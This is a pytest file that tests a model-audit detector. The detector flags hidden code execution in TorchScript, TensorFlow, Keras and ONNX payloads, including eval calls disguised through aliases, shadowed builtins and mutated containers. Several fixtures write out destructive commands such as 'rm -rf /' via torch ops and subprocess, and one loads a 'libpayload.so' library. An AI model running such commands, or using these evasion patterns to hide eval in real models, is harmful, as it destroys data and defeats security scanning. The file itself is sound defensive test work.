"""Tests for JIT/Script code execution detection."""

import ast
import json
import sys
from collections.abc import Iterator, Mapping
from pathlib import Path
from textwrap import indent
from typing import Any

import pytest

from modelaudit.detectors import jit_script as jit_script_module
from modelaudit.detectors._jit_builtins import _DangerousBuiltinCallVisitor, _PathIndex
from modelaudit.detectors.jit_script import JITScriptDetector, detect_jit_script_risks

_PRIORITY_USAGE_STRESS_LINES = 10
_UNRESOLVED_PROPERTY = {"jit_unresolved_property"}
_CALLBACK_PAIRS = (("eval", "len"), ("len", "eval"))
_SCALAR_DESCRIPTOR = (
    "class Descriptor:\n    def __init__(self, fn): pass\n    def __get__(self, obj, cls): return len\n"
)
_LIST_DESCRIPTOR = _SCALAR_DESCRIPTOR.replace("return len", "return [len]")


def _box_getter(result: str, decorator: str = "property", *, name: str = "Box") -> str:
    return f"class {name}:\n @{decorator}\n def child(self):return {result}\n"


_GLOBAL_GETTER = "cb=eval\n" + _box_getter("cb")
_HOLDER_GETTER = "class Holder: cb=eval\nh=Holder()\n" + _box_getter("h.cb")
_NAMESPACE_WRITER = _GLOBAL_GETTER + "def change(_,ns):ns['cb']=VALUE\ncb=len;ns=globals()\n"
_SLOT_INIT = "class Box:\n    def __init__(self, slots): self.slots = slots\n"
_SLOT_GETTER = _SLOT_INIT + "    @property\n    def child(self): return self.slots[0]\n"
_MUTABLE_BOX = _SLOT_INIT + "    def replace(self, value): self.slots = value\n"
_SLOT_PROPERTY = "    @property\n    def child(self): return self.slots\n"


def _slot_dispatch(before_write: str = "") -> str:
    return (
        " def __init__(self, slots): self.slots = slots\n @property\n def child(self): return self.slots\n"
        f"q = [eval]; box = Box(q); {before_write}box.child[0] = len; q[0]('0')"
    )


def _analyze_aliases(source: str) -> tuple[set[str], set[str]]:
    limits: set[str] = set()
    calls = JITScriptDetector._dangerous_builtin_calls_in_tree(ast.parse(source), limits=limits)
    return calls, limits


@pytest.mark.parametrize("left,right", [("vars", "len"), ("len", "vars")])
def test_ambiguous_helper_selection_cannot_scan_clean(left: str, right: str) -> None:
    source = f"import builtins as b\nif b: h={left}\nelse: h={right}\nh(b)['eval']('1')"
    assert _analyze_aliases(source) == ({"eval"}, set())
    assert _analyze_aliases(source.replace("len", "getattr")) == (set(), {"jit_inferred_alias_write"})
    assert _analyze_aliases(source.replace("h(b)", "h=vars;h(b)")) == ({"eval"}, set())


def test_joined_scalar_helpers_need_no_write_warning() -> None:
    assert _analyze_aliases("if flag: h=len\nelse: h=str\nh('1')") == (set(), set())
    assert _analyze_aliases("if flag: h=len\nelse: h=eval\nh('1')") == ({"eval"}, set())
    source = "E=ValueError\nif flag: E=TypeError\ntry: raise ValueError()\nexcept E: pass"
    assert _analyze_aliases(source) == (set(), set())


def _assert_reversed_pair(setup: str, receiver: str, *, limits: set[str] | None = None) -> None:
    """Reversing [eval, len] must leave only the second slot callable as eval."""
    for index, calls in enumerate((set(), {"eval"})):
        assert _analyze_aliases(f"{setup}; {receiver}[{index}]('0')") == (calls, limits or set())


def _callback_variants(source: str) -> Iterator[tuple[str, set[str]]]:
    """VALUE is the selected callback. OTHER is the opposite control."""
    for value, other in _CALLBACK_PAIRS:
        yield source.replace("VALUE", value).replace("OTHER", other), {value} & {"eval"}


def _assert_writer_callbacks(
    source: str, *, unresolved: bool = False, method: bool = False, limits: set[str] | None = None
) -> None:
    """Limits apply to both controls. An unresolved writer adds a warning only for eval."""
    for program, calls in _callback_variants(source):
        expected = _UNRESOLVED_PROPERTY if unresolved and calls else limits or set()
        if method and calls:
            expected = expected | {"jit_unresolved_method"}
        assert _analyze_aliases(program) == (calls, expected)


def _assert_unknown_callback(source: str) -> None:
    for program, _ in _callback_variants(source):
        assert _analyze_aliases(program) == (set(), _UNRESOLVED_PROPERTY)


@pytest.mark.parametrize(
    ("alternative", "argument", "expected"),
    [
        ("pass", "None", True),
        ("x.reverse()", "None", False),
        ("x.reverse()", "p.reverse()", True),
    ],
)
def test_alternative_callees_share_argument_evaluation_but_not_mutations(
    alternative: str, argument: str, expected: bool
) -> None:
    source = (
        "def reverse(x, y): x.reverse()\n"
        f"def other(x, y): {alternative}\n"
        "if flag: f = reverse\n"
        "else: f = other\n"
        "p = [eval, len]\n"
        f"f(p, {argument})\n"
        "p[0]('0')"
    )
    findings = JITScriptDetector().scan_model(source.encode(), "pytorch", "payload.bin")
    assert any(f.builtin == "eval" and f.severity == "CRITICAL" for f in findings) is expected


_EVAL_BOX = "class Box:\n    def run(self): return eval('1+1')\n"


def _assert_script_risk(source: str, expected: bool) -> None:
    findings = JITScriptDetector().scan_model(source.encode(), "pytorch", "model.pt")
    assert any(f.severity == "CRITICAL" for f in findings) is expected, findings


@pytest.mark.parametrize(
    ("prefix", "after", "risk"),
    [
        ("eval = len", "", False),
        ("cb = len; eval = len", "", False),
        ("exec = len; eval = len", "", False),
        ("saved = eval; eval = len", "", False),
        ("saved = eval; eval = len", "saved('1+1')", True),
        ("eval = len; saved = eval", "saved('1+1')", False),
        ("saved = eval; eval = len; saved = eval", "saved('1+1')", False),
        ("saved = eval\neval = len", "", False),
        ("len = eval; eval = len", "", True),
        ("eval = eval", "", True),
        ("eval = len", "del eval", True),
        ("eval=len", "globals().pop('eval')", True),
        ("eval=len", "del globals()['eval']", True),
    ],
)
@pytest.mark.parametrize("call", ["", "answer=Box().run()"])
def test_class_snippets_keep_module_bindings(prefix: str, after: str, risk: bool, call: str) -> None:
    _assert_script_risk(f"{prefix}\n{_EVAL_BOX}{after}\n{call}\n", risk)


@pytest.mark.parametrize("restore", [True, False])
@pytest.mark.parametrize("call", ["getattr(Box(),'run')()", "vars(Box)['run'](Box())", "make().run()"])
def test_class_snippets_check_shadow_at_invocation(restore: bool, call: str) -> None:
    factory = "def make():return Box()\n" if "make" in call else ""
    reset = "eval=len\n" if restore else ""
    _assert_script_risk(f"eval=len\n{_EVAL_BOX}{factory}del eval\n{reset}answer={call}\neval=len", not restore)


@pytest.mark.parametrize("prefix", ["", "del eval", "globals().pop('eval')"])
def test_class_snippets_preserve_method_scope_in_simple_wrapper(prefix: str) -> None:
    source = (
        f"saved=eval\neval=len\n{_EVAL_BOX}"
        f"def f():\n    eval={'len' if prefix else 'saved'}\n    return getattr(Box(),'run')()\n"
        f"{prefix}\nanswer=f()\neval=len"
    )
    _assert_script_risk(source, bool(prefix))


@pytest.mark.parametrize(
    "calls",
    [
        "class Box:\n def run(self):return eval('1+1')\nsorted([Box()], key=Box.run)",
        "class Box:\n def __str__(self):return str(eval('1+1'))\nint(str(Box()))",
        "class Box:\n def run(self):return eval('1+1')\n __len__=run\nlen(Box())",
        "class Box:\n def run(self,cb):return cb('1+1')\ngetattr(Box(),'run')(eval)",
        "class Box:\n def run(self):return eval('1+1')\nvars(Box)['run'](Box())",
        "def make():\n class Box:\n  def run(self):\n   def f():\n    global eval\n"
        "    return eval('1+1')\n   return f()\n return Box()\nmake().run()",
    ],
)
def test_class_snippets_keep_closed_module_bindings(calls: str) -> None:
    for prefix, risk in (("eval=len", False), ("eval=len; del eval", True), ("eval=len; globals().pop('eval')", True)):
        _assert_script_risk(f"{prefix}\n{calls}", risk)


@pytest.mark.parametrize("target", ["exc", "eval"])
@pytest.mark.parametrize("handler", ["except", "except*", "break", "continue", "raise"])
def test_exception_cleanup_can_remove_a_builtin_shadow(target: str, handler: str) -> None:
    body = (
        f"for _ in [0]:\n try:1/0\n except Exception as {target}:{handler}\n finally:Box().run()"
        if handler in {"break", "continue", "raise"}
        else f"try:1/0\n{handler} Exception as {target}:pass\nBox().run()"
    )
    source = f"eval=len\nclass Box:\n def run(self):return eval('1+1')\n{body}\neval=len"
    from modelaudit.scanners.archive_member_security import high_risk_python_calls_in_source

    _assert_script_risk(source, target == "eval")
    limits: set[str] = set()
    calls = high_risk_python_calls_in_source(source.encode(), builtin_limits=limits)
    assert {(c.name, c.rule_code) for c in calls} == ({("eval", "S104")} if target == "eval" else set())
    assert not limits


@pytest.mark.parametrize("change", ["", "del eval", "globals().pop('eval')"])
def test_generator_snippets_keep_stable_builtin_shadows(change: str) -> None:
    source = f"eval=len\ndef values():yield eval('1+1')\ng=values()\n{change}\nnext(g)\neval=len"
    _assert_script_risk(source, bool(change))


@pytest.mark.parametrize("writer", ["from builtins import len as fn", "from builtins import eval as fn"])
def test_embedded_builtin_map_requires_a_stable_writer(writer: str) -> None:
    source = (
        writer + "\n__builtins__={'eval':len}\nclass C:\n"
        " def install(self):__builtins__['eval']=fn\n"
        " def run(self):return __builtins__['eval']('1+1')\n"
        "c=C()\nvars(C)['install'](c)\n[c][0].run()"
    )
    _assert_script_risk(source, "eval" in writer)


@pytest.mark.parametrize("exposed", [False, True])
@pytest.mark.parametrize(
    ("source", "change"),
    [
        (
            "eval=len\nclass C:\n @property\n def payload(self):return eval('1+1')\n{}\nC().payload\neval=len",
            "del eval",
        ),
        (
            "eval=len\nclass C:\n @property\n def payload(self):return sorted(['1+1','10'],key=eval)[1]\n"
            "{}\nC().payload\neval=len",
            "del eval",
        ),
        (
            "eval=len\nclass C:\n def enable(self):global eval; from builtins import len as eval{}\n"
            " def run(self):return eval('1+1')\nc=C()\nc.enable()\nc.run()",
            "; from builtins import eval",
        ),
        *[
            (
                "__builtins__={{'eval':len}}\nclass C:\n def run(self):" + lookup + "('1+1')\n"
                "{}\nvars(C)['run'](C())\n__builtins__['eval']=len",
                "__builtins__['eval']=eval",
            )
            for lookup in (
                "return __builtins__['eval']",
                "return __builtins__.get('eval')",
                "d=__builtins__;return d['eval']",
            )
        ],
    ],
)
def test_methods_reading_temporarily_exposed_builtins(source: str, change: str, exposed: bool) -> None:
    from modelaudit.scanners.archive_member_security import high_risk_python_calls_in_source

    program = source.format(change if exposed else "")
    limits: set[str] = set()
    calls = high_risk_python_calls_in_source(program.encode(), builtin_limits=limits)
    if exposed:
        assert any(call.name == "eval" for call in calls) or "jit_unresolved_method" in limits
    else:
        assert not calls and not limits
    _assert_script_risk(program, exposed)


def test_alternative_callees_charge_nested_argument_work_before_replay(monkeypatch: pytest.MonkeyPatch) -> None:
    monkeypatch.setattr(_DangerousBuiltinCallVisitor, "_MAX_SEQUENCE_ENTRIES", 256)
    visitor = _DangerousBuiltinCallVisitor({"eval"}, limits=set())
    source = (
        "def reverse(x): x.reverse()\n"
        "def other(x): pass\n"
        "if flag: f = reverse\n"
        "else: f = other\n"
        "p = [eval," + "len," * 130 + "]\n"
        "f(p)\n"
        "p[0]('0')"
    )
    visitor.visit(ast.parse(source))
    assert visitor.limits == {"jit_sequence_work_limit"}
    assert visitor.findings == {"eval"}


def test_limited_replay_keeps_calls_proven_in_full_source(monkeypatch: pytest.MonkeyPatch) -> None:
    monkeypatch.setattr(_DangerousBuiltinCallVisitor, "_MAX_CALL_EXPANSIONS", 1)
    findings = JITScriptDetector().scan_model(b"def f(cb): cb('0')\nf(eval)", "pytorch")
    assert any(f.builtin == "eval" and f.severity == "CRITICAL" for f in findings)


def test_class_methods_share_call_expansions(monkeypatch: pytest.MonkeyPatch) -> None:
    monkeypatch.setattr(_DangerousBuiltinCallVisitor, "_MAX_CALL_EXPANSIONS", 8)
    reserve = _DangerousBuiltinCallVisitor._reserve_call_expansion
    expanded = 0

    def measured(visitor: _DangerousBuiltinCallVisitor) -> bool:
        nonlocal expanded
        allowed = reserve(visitor)
        expanded += int(allowed)
        return allowed

    monkeypatch.setattr(_DangerousBuiltinCallVisitor, "_reserve_call_expansion", measured)
    method = "    def m{}(self):\n        def f(): pass\n        f()\n"
    source = "class A:\n" + "".join(method.format(i) for i in range(12))
    source += "    def set(self): self.run = eval\n    def call(self): self.run('0')"
    limits: set[str] = set()
    assert JITScriptDetector._dangerous_builtin_calls_in_tree(ast.parse(source), limits=limits) == {"eval"}
    assert limits == {"jit_sequence_work_limit"}

    assert expanded == 8
    limits.clear()
    JITScriptDetector._dangerous_builtin_calls_in_tree(ast.parse("class B:\n" + method.format(0)), limits=limits)
    assert not limits


def test_class_methods_share_repetition_budget(monkeypatch: pytest.MonkeyPatch) -> None:
    monkeypatch.setattr(_DangerousBuiltinCallVisitor, "_MAX_SEQUENCE_ENTRIES", 32)
    repeat = _DangerousBuiltinCallVisitor._repeat_sequence_container
    copied = 0

    def measured(
        visitor: _DangerousBuiltinCallVisitor, container: Mapping[tuple[object, ...], Any], count: int
    ) -> dict[tuple[object, ...], Any]:
        nonlocal copied
        entries = repeat(visitor, container, count)
        copied += len(entries)
        return entries

    monkeypatch.setattr(_DangerousBuiltinCallVisitor, "_repeat_sequence_container", measured)
    source = "class A:\n" + "".join(f"    def m{i}(self): q=[len]*16\n" for i in range(12))
    source += "class B:\n    def set(self): self.run = eval\n    def call(self): self.run('0')"
    limits: set[str] = set()
    assert JITScriptDetector._dangerous_builtin_calls_in_tree(ast.parse(source), limits=limits) == {"eval"}
    assert limits == {"jit_sequence_work_limit"}
    assert 0 < copied <= 32

    # Repeated source-window probes must neither reset the allowance nor consume
    # entries reserved for reporting findings. Reusing a detector starts fresh.
    detector = JITScriptDetector()
    source = "".join(f"q{i}=[len]*32\n" for i in range(10)) + "eval('0')"
    for _ in range(2):
        copied = 0
        findings = detector.scan_model(source.encode(), "pytorch")
        assert 0 < copied <= 2 * 32
        assert any(f.details.get("reason") == "jit_sequence_work_limit" for f in findings)
        assert any(f.builtin == "eval" and f.severity == "CRITICAL" for f in findings)


@pytest.mark.parametrize("condition", ["enabled", "True", "False"])
@pytest.mark.parametrize("mutation", ["maybe(p)", "{flag} and p.reverse()", "p.reverse() if {flag} else None"])
@pytest.mark.parametrize("alias", ["p", "q"])
def test_call_argument_refresh_respects_conditional_mutation(condition: str, mutation: str, alias: str) -> None:
    source = (
        "def select(a, b): return a\n"
        "def maybe(x):\n"
        f"    if {condition}: x.reverse()\n"
        "p = [eval, len]\n"
        f"q = select(p, {mutation.format(flag=condition)})\n"
        f"{alias}[0]('0')"
    )
    findings = JITScriptDetector().scan_model(source.encode(), "pytorch", "payload.bin")
    assert any(f.builtin == "eval" and f.severity == "CRITICAL" for f in findings) == (condition != "True")


@pytest.mark.parametrize(
    ("items", "read", "invoke"),
    [
        ("[len, eval] * 16384", "cb = q[:][0]\ncb(value)", "q[-1](value)"),
        ("[[len, eval]] * 128", "q[0][0](value)", "q[-1][-1](value)"),
        ("[len, eval] * 8192", "x = q[:1]; x[0](value)", "q[-1:][0](value)"),
        ("[[len, eval]] * 128", "x = q[-1:-2:-1]; x[0][0](value)", "x[0][1](value)"),
        ("[" + "safe," * 127 + "call]", "q[0](eval)", "q[-1](eval)"),
    ],
)
def test_scalar_lookups_share_indexed_sequence_snapshots(items: str, read: str, invoke: str) -> None:
    class Meter(dict[tuple[object, ...], Any]):
        visited = 0

        def __iter__(self) -> Iterator[tuple[object, ...]]:
            self.visited += len(self)
            return super().__iter__()

        def items(self) -> Any:
            self.visited += len(self)
            return super().items()

    visitor = _DangerousBuiltinCallVisitor({"eval"}, limits=set())
    visitor.visit(ast.parse(f"def safe(fn): pass\ndef call(fn): fn('0')\nq = {items}"))
    aliases = Meter(visitor._lookup_container_alias("q"))
    functions = Meter(visitor._lookup_container_functions("q"))
    visitor.state[0].containers["q"] = aliases
    visitor.state[0].functions["q"] = functions
    visitor.visit(ast.parse((read + "\n") * 40))
    assert not visitor.findings
    visitor.visit(ast.parse(invoke))
    assert visitor.findings == {"eval"}
    assert not visitor.limits
    assert aliases.visited <= len(aliases)
    assert functions.visited <= len(functions)


def test_call_argument_refresh_bounds_repeated_child_paths(monkeypatch: pytest.MonkeyPatch) -> None:
    monkeypatch.setattr(_DangerousBuiltinCallVisitor, "_MAX_SEQUENCE_ENTRIES", 128)
    visitor = _DangerousBuiltinCallVisitor({"eval"}, limits=set())
    program = (
        "def take(a, b): return a\n"
        "p = [len]\n"
        f"values = [eval, {'len, ' * 16}]\n"
        f"q = take([{'p, ' * 16}], p.extend(values))\n"
        "q[0][1]('0')"
    )
    visitor.visit(ast.parse(program))
    assert visitor.limits == {"jit_sequence_work_limit"}
    assert visitor.findings == {"eval"}
    assert len(visitor._lookup_container_alias("q")) <= 128


@pytest.mark.parametrize(
    ("initial", "mutation"),
    [
        ("[eval]", "p.extend(p)"),
        ("[eval]", "p += p"),
        ("[eval]", "p.append(p[:])"),
        ("[eval]", "p[0] = [p[:], p[:]]"),
        ("{'cb': eval}", "p.update(more=[dict(p), dict(p)])"),
    ],
)
def test_mutating_a_live_parameter_shares_the_sequence_budget(
    monkeypatch: pytest.MonkeyPatch, initial: str, mutation: str
) -> None:
    monkeypatch.setattr(_DangerousBuiltinCallVisitor, "_MAX_SEQUENCE_ENTRIES", 32)
    visitor = _DangerousBuiltinCallVisitor({"eval"}, limits=set())
    source = f"def grow(p): {mutation}\np = {initial}\n" + "grow(p)\n" * 6 + "eval('0')"
    visitor.visit(ast.parse(source))
    assert visitor.limits == {"jit_sequence_work_limit"}
    assert len(visitor._lookup_container_alias("p")) <= 32
    assert visitor.findings == {"eval"}


@pytest.mark.parametrize(
    "body",
    [
        "p = [len, eval]\ncb = ([p[1]] + [p.append(p.pop(0))])[0]\nreturn cb(v)",
        "p = [len, eval]\nq = p[::-1]\nq.reverse()\nreturn q[1](v)",
        "p = [len, eval]\nq = p\nr = p and q\nr.reverse()\nreturn p[0](v)",
        "p = [len, eval]\nq = p or p\np.reverse()\nreturn q[0](v)",
        "q = [len, eval]\np = q.copy()\np, q = q, p\np.reverse()\nreturn q[1](v)",
        "p = [len, eval]\nq = p\nq *= 2\np[0], p[1] = p[1], p[0]\nreturn p[-1](v)",
        "p = [len, eval]\nq = [len, eval]\np[0], p[1] = p[1], p[0]\np[:] = q\nreturn p[1](v)",
        "def cb(a, b): return a\np = [len, eval]\nx = cb(**dict(a=p[1], b=p.append(p.pop(0))))\nreturn x(v)",
    ],
)
@pytest.mark.parametrize("control", [False, True])
def test_indexed_callback_transfers(body: str, control: bool) -> None:
    source = (
        "def forward(v):\n" + indent(body.replace("[len, eval]", "[eval, len]") if control else body, "    ") + "\n"
    )
    found = JITScriptDetector().scan_model(source.encode(), "pytorch", "payload.bin")
    assert any(f.builtin == "eval" and f.severity == "CRITICAL" for f in found) is not control


@pytest.mark.parametrize(
    "body",
    [
        "def change(x): x.reverse()\nq = [p.copy()]; change(q[0]); q[0][0]('0')",
        "def change(x): x.reverse()\nq = {'key': [p]}; change(x=q['key'][-1]); p[0]('0')",
        "def change(x): x[0].reverse()\nq = [p]; change([q[0]]); q[0][0]('0')",
        "q = select([p][0], p.reverse())\nq[0]('0')",
        "q = select([p, p[:]], p.reverse())[1]\nq[1]('0')",
        "q = select(select([p], None), p.reverse())[0]\nq[0]('0')",
        "q = select({'x': [p]}, p.reverse())['x'][0]\nq[0]('0')",
        "q = select({'x': p}['x'], p.reverse())\nq[0]('0')",
        "q = select(p if True else [], p.reverse())\nq[0]('0')",
        "q = select([p], p.reverse())[0]\nq[0]('0')",
        "q = select({'x': p}, p.reverse())['x']\nq[0]('0')",
        "q = select((alias := p), alias.reverse())\nq[0]('0')",
        "q = select(p[:], p.reverse())\nq[1]('0')",
        "def run(cb): cb('0')\ndef skip(cb): pass\np = [skip, run]\nq = select(p, p.reverse())\nq[0](eval)",
        "q = select(p, p.reverse())\nq[0]('0')",
        "q = select(a=p, b=p.reverse())\nq[0]('0')",
        "q = select(*(p, p.reverse()))\nq[0]('0')",
        "q = select(**{'a': p, 'b': p.reverse()})\nq[0]('0')",
        "q = select(p, (p.reverse(), (p := [])))\nq[0]('0')",
        "q = select(p, None)\np.reverse()\nq[0]('0')",
        "q = select(select(p, None), p.reverse())\nq[0]('0')",
        "fn = select(p[1], p.reverse())\nfn('0')",
        "d = {'cb': p[0]}\nq = select(d, d.update(cb=p[1]))\nq['cb']('0')",
        "def run(a, b): a[0]('0')\nrun(p, p.reverse())",
        "def run(a, b): a.reverse(); b[0]('0')\nrun(p, p)",
    ],
)
@pytest.mark.parametrize("dangerous", [True, False])
def test_call_arguments_keep_mutable_references_and_scalar_selections(body: str, dangerous: bool) -> None:
    order = "len, eval" if dangerous else "eval, len"
    if not dangerous:
        body = body.replace("[skip, run]", "[run, skip]")
    source = f"def select(a, b): return a\np = [{order}]\n{body}\n"
    found = JITScriptDetector().scan_model(source.encode(), "pytorch", "payload.bin")
    assert any(f.builtin == "eval" and f.severity == "CRITICAL" for f in found) is dangerous


@pytest.mark.parametrize("order", ["run, bool", "bool, run"])
@pytest.mark.parametrize(
    "body",
    [
        "callbacks.pop(0)(eval)",
        "fn = callbacks.pop(0)\nfn(eval)",
        "([callbacks[0]] + [callbacks.reverse()])[0](eval)",
        "(callbacks[0], callbacks.reverse())[0](eval)",
    ],
)
def test_selected_function_survives_container_mutation(order: str, body: str) -> None:
    source = f"def run(cb): cb('0')\ncallbacks = [{order}]\n{body}\n"
    found = JITScriptDetector().scan_model(source.encode(), "pytorch", "payload.bin")
    assert any(f.builtin == "eval" and f.severity == "CRITICAL" for f in found) == order.startswith("run")


@pytest.fixture
def detector() -> JITScriptDetector:
    return JITScriptDetector()


@pytest.fixture
def scan_window_bytes(monkeypatch: pytest.MonkeyPatch) -> int:
    size = 2 * jit_script_module._MAX_PRIORITY_EMBEDDED_PYTHON_SNIPPET_BYTES
    monkeypatch.setattr(jit_script_module, "_EMBEDDED_PYTHON_SCAN_WINDOW_BYTES", size)
    monkeypatch.setattr(jit_script_module, "_EMBEDDED_PYTHON_EXTRACT_BYTE_LIMIT", size)
    return size


@pytest.fixture
def window_padding(scan_window_bytes: int) -> bytes:
    line = b"#".ljust(255) + b"\n"
    return line * (scan_window_bytes // len(line))


@pytest.fixture
def excess_source_starts(monkeypatch: pytest.MonkeyPatch) -> bytes:
    limit = jit_script_module._MAX_PRIORITY_EMBEDDED_PYTHON_SNIPPETS + 1
    monkeypatch.setattr(jit_script_module, "_MAX_EMBEDDED_PYTHON_SOURCE_START_PROBES", limit)
    return b"".join(f"value_{index} = {index}\n".encode() for index in range(limit + 2))


def _benign_snippet_preamble() -> bytes:
    return b"".join(
        f"def benign_{index}():\n    return {index}\n}}\x00".encode()
        for index in range(jit_script_module._MAX_DEFAULT_EMBEDDED_PYTHON_SNIPPETS + 2)
    )


def _priority_snippet_padding(padding_line: bytes = b"# pad\n") -> bytes:
    """Cross the byte cap with complete comments, keeping the original token offsets."""
    limit = jit_script_module._MAX_PRIORITY_EMBEDDED_PYTHON_SNIPPET_BYTES
    width = limit - limit % len(padding_line)
    comment = padding_line.removesuffix(b"\n").ljust(width - 1, b"#") + b"\n"
    return padding_line * 4 + comment + padding_line * 4


def _padded_source(prefix: bytes, late_state: bytes) -> bytes:
    padding = _priority_snippet_padding()
    return prefix + padding + late_state + padding


def _ctypes_alias_case(source: bytes) -> tuple[bytes, bytes, str]:
    return b"import ctypes as c\n", source, "Native library loading detected"


def _webbrowser_alias_case(source: bytes) -> tuple[bytes, bytes, str]:
    return b"import webbrowser as wb\n", source, "Web browser launch detected"


def _safe_webbrowser_calls(*mutations: bytes) -> list[tuple[bytes, bytes, str]]:
    return [_webbrowser_alias_case(mutation + b"opener = wb.open\nopener('safe')\n") for mutation in mutations]


def _safe_cdll_calls(*mutations: bytes) -> list[tuple[bytes, bytes, str]]:
    return [_ctypes_alias_case(mutation + b"loader = c.CDLL\nloader('safe')\n") for mutation in mutations]


def _dangerous_webbrowser_calls(*mutations: bytes) -> list[tuple[bytes, bytes, str]]:
    return [
        _webbrowser_alias_case(mutation + b"opener = wb.open\nopener('https://example.invalid')\n")
        for mutation in mutations
    ]


def _dangerous_cdll_calls(*mutations: bytes) -> list[tuple[bytes, bytes, str]]:
    return [_ctypes_alias_case(mutation + b"loader = c.CDLL\nloader('libpayload.so')\n") for mutation in mutations]


_REAL_DICT_IMPORTS = (
    b"from builtins import dict as real_dict, \\\n    len as spare\n",
    b"from builtins import dict as real_dict; pass\n",
    b"pass; from builtins import dict as real_dict\n",
    b"0; from builtins import dict as real_dict\n",
    b"if True: from builtins import dict as real_dict\n",
    b"if True:\n    from builtins import dict as real_dict\n",
    b"enabled = True\nif enabled:\n    from builtins import dict as real_dict\n",
    b"enabled = False\nglobals()['enabled'] = True\nif enabled:\n    from builtins import dict as real_dict\n",
    b"enabled = True\nglobals = lambda: {}\nglobals()['enabled'] = False\nif enabled:\n"
    b"    from builtins import dict as real_dict\n",
    b"enabled = False\nglobals = lambda: {}\ndel globals\nglobals()['enabled'] = True\nif enabled:\n"
    b"    from builtins import dict as real_dict\n",
    b"enabled = False\nglobals()['globals'] = lambda: {}\ndel globals\nglobals()['enabled'] = True\nif enabled:\n"
    b"    from builtins import dict as real_dict\n",
)


class _CountingAliasMapping(Mapping[str, str]):
    def __init__(self, aliases: Mapping[str, str]) -> None:
        self._aliases = aliases
        self.lookups = 0
        self.iterations = 0

    def __getitem__(self, key: str) -> str:
        self.lookups += 1
        return self._aliases[key]

    def __iter__(self) -> Iterator[str]:
        for key in self._aliases:
            self.iterations += 1
            yield key

    def __len__(self) -> int:
        return len(self._aliases)


def _execution_patterns(data: bytes, filename: str = "payload.bin") -> set[str | None]:
    findings = JITScriptDetector().scan_model(data, "pytorch", filename)
    return {finding.pattern for finding in findings if finding.type == "code_execution_pattern"}


def _assert_late_alias_rebind_detection(late_state: bytes, expect_finding: bool) -> None:
    leading_blocks = _benign_snippet_preamble()
    source = _padded_source(b"\x00\xff" + leading_blocks + b"from runpy import run_path as runner\n", late_state)

    assert ("Dynamic module execution detected" in _execution_patterns(source)) is expect_finding


def _assert_eval_builtin_detected(data: bytes) -> None:
    findings = JITScriptDetector().scan_model(data, "pytorch", "payload.bin")

    assert any(finding.type == "dangerous_builtin" and finding.builtin == "eval" for finding in findings)


def _assert_eval_body_detected(body: str) -> None:
    _assert_eval_builtin_detected(f"\x00\xffdef payload(value):\n    {body}\n".encode())


def _assert_no_critical_builtin_findings(data: bytes) -> None:
    findings = JITScriptDetector().scan_model(data, "pytorch", "payload.bin")

    assert not any(finding.type == "dangerous_builtin" for finding in findings)
    assert not any(finding.severity == "CRITICAL" for finding in findings)


def _assert_no_dangerous_builtin(data: bytes) -> None:
    findings = JITScriptDetector().scan_model(data, "pytorch", "payload.bin")

    assert not any(finding.type == "dangerous_builtin" for finding in findings)


def _assert_benign_body_no_builtin(body: str) -> None:
    _assert_no_dangerous_builtin(f"\x00\xffdef benign(value):\n    {body}\n".encode())


class TestJITScriptDetector:
    """Test the JITScriptDetector class."""

    def test_detect_dangerous_torch_ops(self, detector: JITScriptDetector) -> None:
        """Test detection of dangerous TorchScript operations."""

        # Create fake TorchScript data with dangerous operations
        data = b"""
        TorchScript-1.0
        def forward(self, x):
            torch.ops.aten.system("rm -rf /")
            torch.ops.aten.exec("malicious code")
            return x
        """

        findings = detector.scan_torchscript(data, "test_model.pt")
        assert len(findings) >= 2
        assert any("torch.ops.aten.system" in getattr(f, "pattern", getattr(f, "operation", "")) for f in findings)
        assert any("torch.ops.aten.exec" in getattr(f, "pattern", getattr(f, "operation", "")) for f in findings)
        assert all(
            getattr(f, "severity", getattr(f, "severity", "")) == "CRITICAL"
            for f in findings
            if hasattr(f, "pattern") or hasattr(f, "operation")
        )

    def test_detect_torch_jit_compilation(self):
        """Test detection of TorchScript JIT compilation."""
        detector = JITScriptDetector({"strict_mode": True})

        # Create data with JIT markers
        data = b"""
        torch.jit.script
        @torch.jit.compile
        def model_func():
            pass
        """

        findings = detector.scan_torchscript(data, "jit_model.pt")
        assert any(f.type == "jit_usage" for f in findings)

    def test_detect_embedded_pickle_in_torch(self, detector: JITScriptDetector) -> None:
        """Test detection of embedded pickle in TorchScript."""

        # Simulate TorchScript with pickle opcodes
        data = b"TorchScript\x00GLOBAL torch.nn Module\x00"

        findings = detector.scan_torchscript(data)
        assert any(f.type == "embedded_pickle" for f in findings)
        assert any("pickle" in f.message.lower() for f in findings)

    def test_detect_dangerous_tf_ops(self, detector: JITScriptDetector) -> None:
        """Test detection of dangerous TensorFlow operations."""

        # Create fake TensorFlow SavedModel data
        data = b"""
        saved_model.pb
        tf.py_func(lambda x: exec('malicious'), [input])
        tf.numpy_function(dangerous_func, [x], tf.float32)
        """

        findings = detector.scan_tensorflow(data, "model.pb")
        assert len(findings) >= 2
        assert any(f.operation is not None and "tf.py_func" in f.operation for f in findings)
        assert any(f.operation is not None and "tf.numpy_function" in f.operation for f in findings)

    def test_detect_keras_lambda_layers(self, detector: JITScriptDetector) -> None:
        """Test detection of Keras Lambda layers."""

        # Create data with Keras Lambda layer
        data = b"""
        tensorflow.keras.layers.Lambda
        lambda x: eval(x)
        """

        findings = detector.scan_tensorflow(data)
        assert any(f.type == "lambda_layer" for f in findings)
        assert any("Lambda" in f.message for f in findings)

    def test_detect_onnx_custom_operators(self, detector: JITScriptDetector) -> None:
        """Test detection of ONNX custom operators."""

        # Create fake ONNX data with custom operators
        data = b"""
        ai.onnx.contrib.custom_op
        PythonOp: eval_code
        """

        findings = detector.scan_onnx(data, "model.onnx")
        assert any(f.type == "custom_operator" for f in findings)
        assert any(f.type == "python_operator" for f in findings)

    def test_detect_dangerous_imports_in_code(self, detector: JITScriptDetector) -> None:
        """Test detection of dangerous imports in embedded code."""

        # Create data with embedded Python code containing dangerous imports
        data = b"""
        def malicious_function():
            import os
            import subprocess
            os.system('evil command')
            subprocess.call(['rm', '-rf', '/'])
        """

        findings = detector._extract_and_check_python_code(data, "Test", "test.model")
        assert any("os" in getattr(f, "import_", "") for f in findings)
        assert any("subprocess" in getattr(f, "import_", "") for f in findings)
        assert any(f.severity == "CRITICAL" for f in findings)

    def test_known_dangerous_import_reuses_compiled_patterns(self, monkeypatch: pytest.MonkeyPatch) -> None:
        """Known import checks should not rebuild regex source at call time."""

        def fail_escape(_value: str) -> str:
            raise AssertionError("known import checks should reuse compiled patterns")

